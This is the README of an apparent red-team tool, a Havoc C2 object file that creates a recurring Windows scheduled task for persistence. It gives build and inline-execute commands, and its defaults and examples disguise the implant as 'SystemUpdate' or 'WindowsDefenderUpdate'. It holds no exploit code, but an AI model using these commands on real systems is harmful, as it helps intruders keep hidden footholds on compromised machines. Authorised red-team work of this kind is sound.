# persistence-schedtask

Scheduled Task Persistence BOF for Havoc C2.

Creates a Windows scheduled task that fires 5 minutes after execution and
repeats on a configurable interval.

## Build

Requires `x86_64-w64-mingw32-gcc`.

```bash
make
```

or from the collection root:

```bash
make
```

Produces `taskv2.o`.

## Usage

```text
inline-execute /path/to/taskv2.o [task_name] [exe_path] [interval]
```

| Argument | Type | Default | Description |
|---|---|---|---|
| `task_name` | wide string | `SystemUpdate` | Name shown in Task Scheduler |
| `exe_path` | wide string | `C:\Windows\Tasks\demon.exe` | Full path to the executable |
| `interval` | wide string | `PT1H` (1 hour) | ISO 8601 repeat duration |

All arguments are optional.  When omitted the defaults above are used.

### Examples

```text
# Use all defaults
inline-execute /path/to/taskv2.o

# Custom task name and executable, default 1-hour interval
inline-execute /path/to/taskv2.o WindowsDefenderUpdate C:\ProgramData\svc.exe

# Custom task name, executable, and 30-minute interval
inline-execute /path/to/taskv2.o WindowsDefenderUpdate C:\ProgramData\svc.exe PT30M
```

Common ISO 8601 duration values: `PT15M` (15 min), `PT30M` (30 min),
`PT1H` (1 hour), `PT4H` (4 hours), `PT12H` (12 hours), `P1D` (1 day).

## Load

Havoc:

```text
inline-execute /path/to/taskv2.o
```

No Aggressor script or Havoc Python module is included.
